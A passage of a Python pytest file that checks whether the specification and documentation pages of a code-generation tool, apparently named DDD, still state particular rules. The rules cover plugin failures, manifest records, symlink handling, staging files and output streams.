        "docs/command_line_interface.rst": (
            "an override naming a plugin check no loaded plugin registers or one its plugin "
            "registers as fixed, a ``--renames`` file,",
        ),
        "docs/consistency_checks.rst": (
            "or an override naming a plugin check no loaded plugin registers or one its plugin "
            "registers as fixed, in which case the findings gathered before the failure are still "
            "printed.",
        ),
        "docs/editor_integration.rst": (
            "A record whose severities name a *plugin's* check that no plugin of the project "
            "registers, or change the severity of one its plugin registers as fixed, is reported "
            "as a ``plugin-invalid`` finding on the project file,",
        ),
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_it(self, page: str) -> None:
        said = flattened(SPEC if page == "SPEC.md" else PAGES[page])
        for phrase in self.SAID[page]:
            assert phrase in said, f"{page} no longer says: {phrase!r}"

    def test_the_diagnostics_say_it(self) -> None:
        entry = flattened(inspect.getsource(CheckInfo))
        for claim in (
            "What the check is reported at where no ``-W`` says otherwise: a :class:`Severity`, "
            "which the entry is held to where it is made.",
            '``"warning"`` is a string and no severity. A plugin\'s check registered with one '
            "passed every rule a plugin is held to, and failed the first run that reported it as "
            "an unexpected ``AttributeError``, and ``ddd checks`` once it had listed the built-in "
            "checks.",
            "Refused here with a ``TypeError``, it is the failure of the module that makes the "
            "entry, which a plugin's is reported as: ``plugin-invalid``, with the reason",
        ):
            assert claim in entry, claim
        verify = flattened(SeverityPolicy.verify.__doc__ or "")
        assert (
            "So is an override naming a check its plugin registered as fixed, ``overridable`` "
            "false, as one naming a fixed built-in check is: accepted, it changed nothing, and the "
            "finding it named was reported at the severity it was written against."
        ) in verify
        assert (
            "in the same words whoever registered it: a built-in check's as the command line is "
            "read, a plugin's once its plugin registered it"
        ) in flattened(diagnostics_module._unchangeable.__doc__ or "")


class TestAListOfWhatAddHandedBackIsSaidToBeFiled:
    """A hook whose return is a list of the findings ``add`` gave it has filed them, and is
    refused as any value but ``None`` is: the specification and the plugin page said that such a
    hook ran none of what it was written to run, which is true of a generator and of an ``async``
    hook."""

    SAID: ClassVar[dict[str, tuple[str, ...]]] = {
        "SPEC.md": (
            "One that returns a generator, or the coroutine of an `async` hook, ran none of what "
            "it was written to run, and one that returns its findings rather than filing them "
            "reported none of them",
            "as is any other value a hook returns, among them a list of what `add` handed back, "
            "though the findings in it were filed and are reported",
        ),
        "docs/plugins.rst": (
            "calling either only makes the generator or the coroutine - and one that hands its "
            "findings back instead of filing them reports none of them",
            "as is any other value a hook returns, among them a list of what ``add`` handed back, "
            "though the findings in it were filed and are reported",
        ),
    }

    STALE: ClassVar[dict[str, str]] = {
        "SPEC.md": "one that returns its findings, a generator or the coroutine of an `async` hook "
        "ran none of what it was written to run",
        "docs/plugins.rst": "calling any of them only makes the list, the generator or the "
        "coroutine",
    }
    """What each said before, of a list that is a hook's findings as of a generator."""

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_what_such_a_hook_ran(self, page: str) -> None:
        said = flattened(SPEC if page == "SPEC.md" else PAGES[page])
        for phrase in self.SAID[page]:
            assert phrase in said, f"{page} no longer says: {phrase!r}"
        assert self.STALE[page] not in said, f"{page} still says: {self.STALE[page]!r}"


class TestAPluginsFailureIsSaidWithItsLine:
    """A failure of a plugin's own code says the type of what it raised, its message and the last
    line of the plugin's code it ran, where it said the message alone (19:M4): the specification
    and the plugin page say what the line holds, and what it holds where none of that code ran."""

    SAID: ClassVar[dict[str, tuple[str, ...]]] = {
        "SPEC.md": (
            "A failure of a plugin's own code, at its import, in a hook or in one of its models, "
            "is said as what the plugin was doing, where it failed and what it raised",
            "Where is the last line of a plugin's own code the failure passed through - a module "
            "loaded as a plugin, or a module of the package one is",
            "where none of that code ran, as for a `SyntaxError` found before the module runs or a "
            "hook that is another module's function, the line says what alone, and a "
            "`SyntaxError` names its own file and line",
            "What is the type of what was raised and its message, the type alone for an empty one, "
            "and the code an exit carries",
        ),
        "docs/plugins.rst": (
            "A failure of the plugin's own code - at its import, in a hook or in one of its "
            "models - says where it failed and what it raised",
            "Where is the last line of a plugin's own code the failure passed through, a module "
            "loaded as a plugin or any module of the package one is",
            "Where none of that code ran - a ``SyntaxError``, found before the module runs, or a "
            "hook that is another module's function - the line says what alone, and a "
            "``SyntaxError`` names its own file and line",
            "What is the type of the exception and its message, the type alone for an empty one",
        ),
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_what_the_line_holds(self, page: str) -> None:
        said = flattened(SPEC if page == "SPEC.md" else PAGES[page])
        for phrase in self.SAID[page]:
            assert phrase in said, f"{page} no longer says: {phrase!r}"


class TestDddTracebackIsStated:
    """``DDD_TRACEBACK`` prints the traceback of a plugin's failure, and of the last resort's
    exception (decision 19.5): the specification and the plugin page say what sets it, what it
    prints and where, and that the two servers print none."""

    SAID: ClassVar[dict[str, tuple[str, ...]]] = {
        "SPEC.md": (
            "Under `DDD_TRACEBACK`, set to any value but the empty one, a command prints the "
            "traceback of each such failure on standard error at the end of its run, after the "
            "line or the finding that reports it",
            "`ddd lsp` and `ddd gui`, which report for as long as they run, print none",
        ),
        "docs/plugins.rst": (
            "Set ``DDD_TRACEBACK`` to any value but the empty one, and a command prints the "
            "traceback of each failure of a plugin's code on standard error, at the end of its "
            "run, after the line or the finding that reports it",
            "and so it does of the ``Exception`` behind a ``ddd: unexpected`` line",
            "``ddd lsp`` and ``ddd gui``, which report for as long as they run, print none",
        ),
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_what_it_prints(self, page: str) -> None:
        said = flattened(SPEC if page == "SPEC.md" else PAGES[page])
        for phrase in self.SAID[page]:
            assert phrase in said, f"{page} no longer says: {phrase!r}"


class TestAPluginsImportIsSharedByTheThreadsThatMeetIt:
    """A plugin file two threads meet at once is imported once, the second waiting for the
    first's import (19:M7): the specification and the plugin page say so beside the import once
    per process."""

    SAID: ClassVar[dict[str, str]] = {
        "SPEC.md": "A thread meeting a module while another imports it waits for that import to "
        "end, so that it is handed the whole module, never one half run",
        "docs/plugins.rst": "it is imported once per process, the threads that meet it meanwhile "
        "waiting for that import and handed the whole module, and reused across every project",
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_the_threads_share_one_import(self, page: str) -> None:
        said = flattened(SPEC if page == "SPEC.md" else PAGES[page])
        assert self.SAID[page] in said, f"{page} no longer says: {self.SAID[page]!r}"


class TestTwoGenerateRunsAtOnceAreSaidUnsupported:
    """Two ``generate`` runs into one directory at once are not supported (decision 19.4,
    19:M11): whatever artefacts each writes, they share the manifest and its stage. The
    specification and the page of the generated artefacts say so beside what they say of two runs
    sharing a directory, and that the cmake module never starts its two runs at once."""

    SAID: ClassVar[dict[str, tuple[str, ...]]] = {
        "SPEC.md": (
            "Two `generate` runs into one directory at once are not supported, even of artefacts "
            "that share no file",
            "they share the manifest, which each may read before the other has written it, and "
            "its stage, which both write under one name, so one of the two can fail, and the "
            "record left behind can name the files of one run alone",
            "The CMake module never starts its two runs at once: the A2L's step after the link "
            "waits for the image",
        ),
        "docs/generated_artefacts.rst": (
            "Two runs into one directory at once are not supported, even of artefacts that share "
            "no file - ``ddd generate c`` and ``ddd generate a2l``, say, started together: they "
            "share the manifest",
            "they share the manifest, which each may read before the other has written it, and "
            "its stage, which both write under one name, so one of the two can fail, and the "
            "manifest left behind can name the files of one run alone",
            "The cmake module never starts its two runs at once: the a2l's step after the link "
            "waits for the image",
        ),
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_two_runs_at_once_are_not_supported(self, page: str) -> None:
        said = flattened(SPEC if page == "SPEC.md" else PAGES[page])
        for phrase in self.SAID[page]:
            assert phrase in said, f"{page} no longer says: {phrase!r}"


class TestWhatStandsAtATargetIsSaid:
    """The writer follows a symbolic link at a target and writes the file it names, the link
    kept, keeps the mode and the owner of a file that is there, and writes through a target that
    is no regular file (19:M9, decision 19.3): the specification, the page of the generated
    artefacts and the reference row of ``dump -o`` say so, and which commands write that way;
    that a directory at a target refuses the write; and that what a run wrote through stays
    written, beside a file it renamed over another, when a later file fails - in SPEC 5 too."""

    SAID: ClassVar[dict[str, tuple[str, ...]]] = {
        "SPEC.md": (
            "A target that is a symbolic link is followed: the file it names is the one written, "
            "staged beside it and renamed onto it, and the link stays a link",
            "A file that is there keeps its mode, and its owner and group where the run may give "
            "them; on Windows a read-only one refuses the rename onto it, and the run fails "
            "naming it",
            "A target that is no regular file - a fifo, or a device such as `/dev/null` or "
            "`NUL` - is written through, with no stage and no rename, and reported `updated`",
            "A directory where a file is to go is no file to write through: the write is refused "
            "at once, and the run stops there with an error naming it",
            "These rules hold of every file written the way `generate` writes an artefact: its "
            "`--dictionary`, and `ddd dump -o`, `ddd build-info -o` and `ddd tool from-elf -o`",
            "except one this run had already renamed over a file that existed before it, which "
            "keeps its new content, and a fifo or a device it had already written through, which "
            "keeps what reached it",
            "so a run that fails before its manifest is in place records nothing, removes no file "
            "before every artefact is in place, and of what it wrote keeps only what a failure "
            "cannot take back ([section 7](#7-tool-interface)): a file it had renamed over one "
            "that existed, and a fifo or a device it had written through",
        ),
        "docs/generated_artefacts.rst": (
            "A target that is a symbolic link is followed: the file it names is the one written, "
            "staged beside it and renamed onto it, so that the link stays a link",
            "A file that is there keeps its mode, and its owner and group where the run may give "
            "them",
            "a file kept read-only stays read-only, and one kept from all but its group stays so",
            "On Windows a read-only file refuses the rename onto it, and the run fails naming it",
            "A target that is no regular file - a fifo, or a device such as ``/dev/null`` or "
            "``NUL`` - is written through, with no stage and no rename",
            "it is reported ``updated``, what it held being nothing a run reads",
            "A directory where a file is to go is no file to write through: the write is refused "
            "at once, with nothing tried again, and the run stops there with an error naming it",
            "except one the run had already renamed over a file that existed before it, which "
            "keeps its new content, and a fifo or a device it had already written through, which "
            "keeps what reached it",
            "All of this holds of every file written the way an artefact is: the ``--dictionary`` "
            "of a run, and what ``ddd dump -o``, ``ddd build-info -o`` and "
            "``ddd tool from-elf -o`` write",
        ),
        "docs/command_line_interface.rst": (
            "A file there keeps its mode, and its owner where the run may give it",
            "a symbolic link there is followed, the file it names written and the link kept, and "
            "a fifo or a device such as ``/dev/null`` is written through",
        ),
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_what_a_target_is_written_as(self, page: str) -> None:
        said = flattened(SPEC if page == "SPEC.md" else PAGES[page])
        for phrase in self.SAID[page]:
            assert phrase in said, f"{page} no longer says: {phrase!r}"


class TestAPathOfTheCommandLineIsSaidFixedBeforeAnyPlugin:
    """A relative path on the command line is made absolute against the directory the command
    started in before any plugin is imported, so that a plugin changing the working directory
    moves none (19:M6): the specification and the command line reference say so, which lines
    keep a path as it was typed, that a message about a file that could not be used may name it
    in full, and the one command that reads its relative paths otherwise."""

    SAID: ClassVar[dict[str, tuple[str, ...]]] = {
        "SPEC.md": (
            "A relative path on the command line names a file in the directory the command was "
            "started in, and is made absolute before any plugin is imported",
            "a plugin that changes the working directory, at its import or in a hook, moves no "
            "path the run reads or writes, a later `--plugin` included, nor the directory the "
            "text report spells the findings' paths against",
            "The lines DDD writes itself about such a path keep it as it was typed: a file "
            "written, updated or removed, a path refused, the deliveries a comparison weighed",
            "A message that a file named on the command line could not be read, or is not what it "
            "should be, may also name that file in full, by its absolute path, beside the spelling "
            "typed or in place of it",
            "`ddd lsp` takes a relative `-b` against each workspace folder instead",
        ),
        "docs/command_line_interface.rst": (
            "A relative path on the command line names a file in the directory the command was "
            "started in, and DDD makes it absolute before it imports any plugin",
            "a plugin that changes the working directory - at its import, or in a hook - moves "
            "no path the run reads or writes, a later ``--plugin`` among them, nor the directory "
            "the findings are spelled against",
            "What DDD itself says of such a path keeps it as it was typed: a file written, "
            "updated or removed, a path refused, the two deliveries a comparison weighed",
            "A message that a file named on the command line could not be read, or is not what it "
            "should be, may also name the file in full, by its absolute path, beside the spelling "
            "typed or in place of it",
            "``ddd lsp`` reads a relative ``-b`` against each workspace folder instead",
        ),
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_where_a_relative_path_is_read(self, page: str) -> None:
        said = flattened(SPEC if page == "SPEC.md" else PAGES[page])
        for phrase in self.SAID[page]:
            assert phrase in said, f"{page} no longer says: {phrase!r}"


class TestWhatTheRecordHoldsIsSaid:
    """The manifest records a digest of the bytes each file was written with, and a run takes back
    a recorded file only while it holds them: one that holds others, or cannot be read, is left
    in place, named in a note that says what is known, and recorded no longer, and a record of
    format 1, which holds no digests, has none of its files taken back (1:M5); a file the record
    names that is, under another spelling, one the run writes is not taken back either (19:M10).
    The specification, the page of the generated artefacts and the command line reference say
    so, and the json status naming a file left in place is listed beside the others."""

    SAID: ClassVar[dict[str, tuple[str, ...]]] = {
        "SPEC.md": (
            "It records the files it wrote there, the artefact each of them came from and a "
            "SHA-256 of the bytes written, in a manifest named `.ddd-manifest.json`",
            "a file the manifest does not name is left alone, whatever it looks like",
            "and so is a file it names that no longer holds the bytes recorded for it - edited or "
            "replaced by hand, or renamed into place by a run that then failed - or that cannot be "
            "read, which the run leaves in place, names in a note, and records no longer, so that "
            "no later run takes it back",
            "A manifest of `format` 1, which a DDD before this one wrote without digests, names "
            "files the run has no bytes to weigh against: it removes none of them either, and "
            "records what it wrote",
            "`status` one of `created`, `updated`, `unchanged`, `removed` and `kept` - the last "
            "two being files an earlier run wrote that this one no longer writes, `removed` taken "
            "away and `kept` left in place because it no longer holds the bytes recorded for it, "
            "or cannot be read, which the text report names in a note",
        ),
        "docs/generated_artefacts.rst": (
            "The manifest also records a digest of the bytes each file was written with, and a "
            "file it names that no longer holds those bytes - edited or replaced by hand, or "
            "renamed into place by a run that then failed - or that cannot be read is not taken "
            "back either: the run leaves it in place, says so in a note, and records it no longer, "
            "so that no later run takes it back",
            "note: 'build/gen/EventLogger.h' does not hold the bytes ddd recorded for it, or "
            "cannot be read: it is left in place, and no longer recorded",
            "one entry per file, naming the artefact that wrote it and the SHA-256 of the bytes "
            "written, or found there unchanged",
            "A manifest of ``format`` 1, which a DDD before this one kept without digests, is read "
            "for its names alone: the run removes none of its files either, having no bytes to "
            "weigh them against, and records what it wrote",
        ),
        "docs/command_line_interface.rst": (
            "``removed`` - or ``kept``, where that file no longer holds the bytes recorded for it, "
            "or cannot be read, and the run leaves it in place, which the text report says in a "
            "note",
        ),
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_what_the_record_holds(self, page: str) -> None:
        said = flattened(SPEC if page == "SPEC.md" else PAGES[page])
        for phrase in self.SAID[page]:
            assert phrase in said, f"{page} no longer says: {phrase!r}"

    SPELLINGS: ClassVar[dict[str, str]] = {
        "SPEC.md": "A recorded file is weighed by what it is on the disk, not by its spelling "
        "alone: one that is, under another name, a file the run writes - a disk that does not tell "
        "case apart names one file both `Sensor.h` and `SENSOR.h` - is no file the run no longer "
        "writes, and stays",
        "docs/generated_artefacts.rst": "A recorded file is weighed by what it is on the disk "
        "rather than by its spelling alone: a disk that does not tell case apart names one file "
        "both ``Sensor.h`` and ``SENSOR.h``, and a run that writes it under one name does not "
        "take it back under the other",
    }
    """A file the record names under one spelling and the run writes under another is one file,
    and stays (19:M10)."""

    @pytest.mark.parametrize("page", sorted(SPELLINGS))
    def test_the_page_says_a_second_spelling_is_one_file(self, page: str) -> None:
        said = flattened(SPEC if page == "SPEC.md" else PAGES[page])
        assert self.SPELLINGS[page] in said, f"{page} no longer says: {self.SPELLINGS[page]!r}"

    def test_the_manifest_shown_is_of_the_format_written(self) -> None:
        """The page shows the document a run writes, in the format this version writes."""
        page = PAGES["docs/generated_artefacts.rst"]
        assert f'"format": {MANIFEST_FORMAT},' in page
        assert '"format": 1,' not in page


class TestWhatAStageIsIsSaid:
    """A stage's name is DDD's own: what a killed run left there - a regular file or a link - is
    taken away before the stage is made afresh, the link never followed, and nothing is written
    through what stands there (19:M9, 19:M15). The specification and the page of the generated
    artefacts say so beside the stage they describe."""

    SAID: ClassVar[dict[str, tuple[str, ...]]] = {
        "SPEC.md": (
            "A stage is named after its target and `.ddd-staging`, a name only DDD gives a file, "
            "and made afresh: a regular file there - the stage of a run killed before it was done "
            "- or a symbolic link is taken away first, the link never followed, and whatever else "
            "stands at that name fails the run at once, naming the artefact",
        ),
        "docs/generated_artefacts.rst": (
            "so that a staging file a crashed run left behind is taken away rather than "
            "accumulated",
            "Since the name is DDD's own, what stands there is looked at first: a regular file or "
            "a symbolic link there is taken away, the link never followed, and the stage is made "
            "afresh, so that nothing is ever written through it; whatever else stands at that name "
            "- a directory - fails the run at once, naming the artefact",
        ),
    }

    SWEPT: ClassVar[dict[str, str]] = {
        "SPEC.md": "Once its manifest is in place, a run that writes also takes away the stage "
        "([section 7](#7-tool-interface)) a run killed before it was done left beside a file the "
        "last manifest or the new one names, or beside the manifest itself. A run that fails "
        "before then takes away no such stage but the one at the name of a stage it makes itself, "
        "which every run that stages a file takes away first; a dry run takes none away",
        "docs/generated_artefacts.rst": "Once its manifest is in place, a run that writes also "
        "takes away the staging file a run killed before it was done left beside a file the "
        "manifest names, or beside the manifest itself: such a file is DDD's by its name, and a "
        "run that no longer writes the file beside it would otherwise never reach it. A run that "
        "fails before then takes away no such file but the one at the name of a stage it makes "
        "itself, which every run that stages a file takes away first; a dry run takes none away",
    }
    """A run that writes takes away, once it is whole, the stage a killed run left beside a
    recorded file; a run that fails before then takes away only what stood at the names of the
    stages it made, and a dry run nothing (19:M15's second half)."""

    BY_ITS_NAME: ClassVar[str] = (
        "Only files the tool itself wrote are ever removed: a file the manifest does not name is "
        "left alone, whatever it looks like - but for the stage of a run, a file DDD itself wrote "
        "under a name only DDD gives a file ([section 7](#7-tool-interface)) - and so is a file it "
        "names"
    )
    """SPEC 5's rule of what a run removes makes room for the stage the sweep takes away, which
    the manifest names nowhere (19:M15), as the page's sentence on the sweep does."""

    def test_the_specification_s_rule_makes_room_for_a_stage(self) -> None:
        assert self.BY_ITS_NAME in flattened(SPEC), f"SPEC.md no longer says: {self.BY_ITS_NAME!r}"

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_what_stands_at_a_stage_s_name(self, page: str) -> None:
        said = flattened(SPEC if page == "SPEC.md" else PAGES[page])
        for phrase in self.SAID[page]:
            assert phrase in said, f"{page} no longer says: {phrase!r}"

    @pytest.mark.parametrize("page", sorted(SWEPT))
    def test_the_page_says_what_a_run_takes_away_beside_a_recorded_file(self, page: str) -> None:
        said = flattened(SPEC if page == "SPEC.md" else PAGES[page])
        assert self.SWEPT[page] in said, f"{page} no longer says: {self.SWEPT[page]!r}"


class TestARunWhoseRecordIsInPlaceIsSaidWhole:
    """The record is renamed last of all, so a run whose record is in place is whole: an interrupt
    arriving then takes nothing back, and the run still ends as interrupted (19:M15). The
    specification and the page of the generated artefacts say so beside what a run that fails
    before then records."""

    SAID: ClassVar[dict[str, tuple[str, ...]]] = {
        "SPEC.md": (
            "so a run that fails before its manifest is in place records nothing",
            "Once the manifest's rename is made the run is whole: an interrupt arriving then "
            "leaves the manifest and the files in place, though the run still ends as interrupted",
        ),
        "docs/generated_artefacts.rst": (
            "so a run that fails before its manifest is in place leaves the previous record "
            "describing what is still on disk",
            "Once the manifest's own rename is made, the run is whole: an interrupt arriving then "
            "leaves the manifest and the files in place, though the run still ends as interrupted",
        ),
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_a_run_whose_record_is_in_place_is_whole(self, page: str) -> None:
        said = flattened(SPEC if page == "SPEC.md" else PAGES[page])
        for phrase in self.SAID[page]:
            assert phrase in said, f"{page} no longer says: {phrase!r}"


class TestWhatTheStandardStreamsCarryIsSaid:
    """Both standard streams carry utf-8; standard output ends each line with a line feed alone on
    every system (decision 9.5, 9:M13), and standard error writes what it cannot encode as its
    escape (17:M3, 19:M12): the specification and the command line page say so."""

    SAID: ClassVar[dict[str, tuple[str, ...]]] = {
        "SPEC.md": (
            "Both streams carry UTF-8 on every system, and standard output ends each line with a "
            "line feed alone, on Windows as well, so that a listing read line by line carries no "
            "carriage return and `ddd dump > d.json` writes the bytes `ddd dump -o d.json` writes.",
            "Standard error writes a character it cannot encode as its escape, `\\ud800` for a "
            "lone surrogate, so that a finding or a refusal of the command line quoting one is "
            "still said.",
        ),
        "docs/command_line_interface.rst": (
            "Both streams carry UTF-8 on every system. Standard output ends every line with a line "
            "feed alone, on Windows as well, so that ``ddd sources`` read line by line in a shell "
            "gives paths with no carriage return on their end, and ``ddd dump project.ddd.json > "
            "baseline.json`` writes the very bytes ``-o baseline.json`` writes.",
            "Standard error writes a character it cannot encode as its escape - ``\\ud800`` for a "
            "lone surrogate - so that a finding or a refusal of the command line quoting one is "
            "still reported.",
        ),
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_what_the_streams_carry(self, page: str) -> None:
        said = flattened(SPEC if page == "SPEC.md" else PAGES[page])
        for phrase in self.SAID[page]:
            assert phrase in said, f"{page} no longer says: {phrase!r}"


class TestThatAFindingIsOneLineIsSaid:
    """The text report writes a control character a finding quotes as ``\\xNN``, so that each
    finding and each note is one line, and the json carries the text as it is (17:M4): the
    specification and the command line page say so."""

    SAID: ClassVar[dict[str, str]] = {
        "SPEC.md": "its notes indented beneath it, each one line: a control character in either, a "
        "line feed or the escape that opens a terminal sequence, is written `\\xNN`, where the "
        "JSON carries the text as it is;",
        "docs/command_line_interface.rst": "A finding is one line, and each of its notes another, "
        "whatever it quotes: the text report writes a control character - a line feed, or the "
        "escape that opens a terminal sequence - as ``\\xNN``, while ``--format json`` carries "
        "the text as it is.",
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_a_finding_is_one_line(self, page: str) -> None:
        said = flattened(SPEC if page == "SPEC.md" else PAGES[page])
        assert self.SAID[page] in said, f"{page} no longer says: {self.SAID[page]!r}"


class TestTheJsonOfARunThatStoppedEarlyIsSaid:
    """``list --format json`` carries ``project`` null and its two lists empty where it resolved no
    project, and ``generate --format json`` carries ``generated`` empty where it stopped before it
    wrote (9:M3): the specification and the command line page say so."""

    SAID: ClassVar[dict[str, str]] = {
        "SPEC.md": "Where a run stops short - at a project it could not resolve, or, for "
        "`generate`, at the errors that keep it from writing - `list` carries `project` null and "
        "`components` and `variables` empty, and `generate` carries `generated` empty, so that a "
        "script finds those keys on such a run too.",
        "docs/command_line_interface.rst": "Where a run stops short - at a project it could not "
        "resolve, or, for ``generate``, at the errors that keep it from writing - ``list`` answers "
        "with the same keys, ``project`` null and ``components`` and ``variables`` empty, and "
        "``generate`` with ``generated`` empty, so that a script reading one finds it on such a "
        "run too.",
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_what_such_a_run_carries(self, page: str) -> None:
        said = flattened(SPEC if page == "SPEC.md" else PAGES[page])
        assert self.SAID[page] in said, f"{page} no longer says: {self.SAID[page]!r}"


class TestWhatALineToAClosedStderrEndsARunAtIsSaid:
    """The line a usage error, an interrupt or the last resort ends a run with is given up where
    standard error's reader has gone, and the run ends at the code that line comes with, 130 or 2
    (19:I3, 9:M1, 19:M3): the specification and the command line page say so, and the
    specification's rule of a closed standard error speaks of the report a run owed there, as the
    page's does, rather than of any write, which bound an interrupt to 2."""

    SAID: ClassVar[dict[str, str]] = {
        "SPEC.md": "The one line a usage error, an interrupt or an `Exception` no command reports "
        "in words ends a run with is given up where that reader has gone, and the run ends at the "
        "code it would have ended at: 130 for the interrupt, and 2 for the other two.",
        "docs/command_line_interface.rst": "The one line a usage error, an interrupt or an "
        "``Exception`` no command reports in words ends a run with is given up where that reader "
        "has gone, and the run ends at the code it would have ended at: ``130`` for the interrupt, "
        "and ``2`` for the other two.",
    }

    STALE: ClassVar[str] = "by the time the run writes to it is never 0"
    """What the specification said before, of any write the run made there."""

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_what_such_a_run_ends_at(self, page: str) -> None:
        said = flattened(SPEC if page == "SPEC.md" else PAGES[page])
        assert self.SAID[page] in said, f"{page} no longer says: {self.SAID[page]!r}"
        assert self.STALE not in said, f"{page} still says: {self.STALE!r}"


class TestThatAClausesLineIsOneLineIsSaid:
    """The line a usage error, an interrupt or the last resort ends a run with is one line,
    whatever its message holds, its control characters written as a finding's are (19:M3), while a
    command line the parser refuses is answered in the parser's own words: the specification and
    the command line page say so."""

    SAID: ClassVar[dict[str, str]] = {
        "SPEC.md": "That line is one line whatever its message holds, a control character in it "
        "written `\\xNN` as in a finding; a command line the parser itself refuses is answered in "
        "the parser's own words instead, its usage and then its error, printed as it writes them.",
        "docs/command_line_interface.rst": "That line is one line whatever its message holds, a "
        "control character in it written ``\\xNN`` as in a finding; a command line the parser "
        "itself refuses is answered in the parser's own words instead, its usage and then its "
        "error, printed as it writes them.",
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_the_line_is_one_line(self, page: str) -> None:
        said = flattened(SPEC if page == "SPEC.md" else PAGES[page])
        assert self.SAID[page] in said, f"{page} no longer says: {self.SAID[page]!r}"


class TestWhatAClosedStdoutLeavesToStderrIsSaid:
    """A run whose reader of standard output has gone says nothing of that pipe, and the traceback
    ``DDD_TRACEBACK`` asks for still follows on standard error (19:M4): the specification and the
    command line page say so, where they said the run ended in silence, which that traceback
    made untrue."""

    SAID: ClassVar[dict[str, str]] = {
        "SPEC.md": "The run says nothing of the pipe its reader left; the traceback of a plugin's "
        "failure that `DDD_TRACEBACK` asks for still follows on standard error.",
        "docs/command_line_interface.rst": "The run says nothing of the pipe its reader left; the "
        "traceback of a plugin's failure that ``DDD_TRACEBACK`` asks for still follows on standard "
        "error.",
    }

    STALE: ClassVar[dict[str, str]] = {
        "SPEC.md": "ends the run in silence at the code",
        "docs/command_line_interface.rst": "the run ends in silence at the code",
    }
    """What each said before, of a run that the traceback does not leave silent."""

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_what_follows_on_standard_error(self, page: str) -> None:
        said = flattened(SPEC if page == "SPEC.md" else PAGES[page])
        assert self.SAID[page] in said, f"{page} no longer says: {self.SAID[page]!r}"
        assert self.STALE[page] not in said, f"{page} still says: {self.STALE[page]!r}"


def test_the_pages_list_ddd_tool_from_elf_among_the_commands_refusing_a_directory() -> None:
    """9:M10 and 19:M13: ``ddd tool from-elf -o`` refuses a directory too, and the lists of
    the commands that do say so, as the sentence reads as complete."""
    for text, tick in ((flattened(SPEC), "`"), (flattened(COMMAND_LINE_INTERFACE), "``")):
        assert (
            f"{tick}ddd compare --renames{tick}, {tick}ddd generate --dictionary{tick} and "
            f"{tick}ddd tool from-elf -o{tick}"
        ) in text


def test_spec_says_a_baseline_run_whose_project_was_not_opened_holds_no_override() -> None:
    """9:M10: the usage errors that follow the analysis, in SPEC 7, leave out the override naming
    a plugin's check when ``ddd check --baseline`` could not open its project, there being no
    plugin to hold it to."""
    assert (
        "an override naming a plugin check that no loaded plugin registers, or one its plugin "
        "registers as fixed, which is held until "
        "the project is read ([section 3.11](#311-plugins)) and not held at all by a "
        "`ddd check --baseline` run whose project could not be opened, which has no plugin to "
        "hold it to"
    ) in flattened(SPEC)


def test_the_pages_say_their_transcripts_are_bash_and_spell_the_one_that_differs() -> None:
    """4:I4: ``ddd id --assign components/*.ddd.json`` failed where the shell leaves a pattern
    alone, and no page said its transcripts are bash. ``test_transcripts`` runs them through bash
    on every system, so the three pages say so, and give the spelling PowerShell reads
    differently."""
    pages = (
        ("docs/getting_started.rst", "``", "on this page"),
        ("docs/comparing_deliveries.rst", "``", "on this page"),
        ("docs/command_line_interface.rst", "``", "on this page"),
    )
    for page, tick, where in pages:
        assert (
            f"The transcripts {where} are bash. The one spelling PowerShell reads differently, "
            f"running the tool from a checkout as {tick}PYTHONPATH=src python -m ddd{tick}, is "
            f'{tick}$env:PYTHONPATH = "src"; python -m ddd{tick} there.'
        ) in flattened(PAGES[page]), page


def test_the_pages_say_what_ddd_id_expands_and_how_it_words_a_file_it_skipped() -> None:
    """4:I4 and branch 1's entry on what ``ddd id`` reports: a pattern the shell left alone is
    read against the directory the run started in, each skipped file is worded by its reason, and
    a read-only file is reported only where there is an id to write into it."""
    for text, tick, zero, one in (
        (flattened(SPEC), "`", "0", "1"),
        (flattened(COMMAND_LINE_INTERFACE), "``", "``0``", "``1``"),
    ):
        assert (
            f"an argument naming no file but holding one of {tick}*{tick}, {tick}?{tick} and "
            f"{tick}[{tick} is read as a pattern, against the directory the run started in, as "
            f"{tick}cmd{tick} and powershell, which leave it unexpanded, need it to be: its "
            f"matches are sorted, {tick}**{tick} is read as an {tick}includes{tick} entry reads "
            f"it, and a pattern matching no file is reported as such, the run exiting {one}"
        ) in text.casefold()
        assert (
            f"the loader's own for a file that is not read as json, {tick}changed while it was "
            f"being stamped{tick} for one saved while the command was at it, and "
            f"{tick}cannot be written{tick} for the others, so that a read-only file is reported "
            "where it has an id to write into it, and a read-only file with nothing to stamp is "
            f"left alone, the run exiting {zero}"
        ) in text
    assert ("or a pattern it was given matched no file, and had to be skipped") in flattened(
        COMMAND_LINE_INTERFACE
    )


def _between(text: str, start: str, end: str) -> str:
    """The part of ``text`` from the line ``start`` begins to the line ``end`` begins."""
    first = text.index(start)
    return flattened(text[first : text.index(end, first)])


_LIBRARY = re.compile(r"header of the C\s+library")
_EXTERNAL = re.compile(r"external\s+type\s+is\s+included\s+from")
_CASE = re.compile(r"without\s+regard\s+to\s+case")
_DEVICE = re.compile(r"Windows\s+(?:keeps\s+for|device)")
_TEMPLATES = re.compile(
    r"asks\s+of\s+``<name>\.h``,\s+the\s+name\s+the\s+example\s+templates\s+give"
)
_EXTERNAL_TYPES = re.compile(r"external\s+type's")
_DOT_SLASH = re.compile(r"leading\s+(?:``|`)\./(?:``|`)\s+ignored")
_LEAD = re.compile(r"generated\s+file's\s+name\s+is\s+one\s+that")
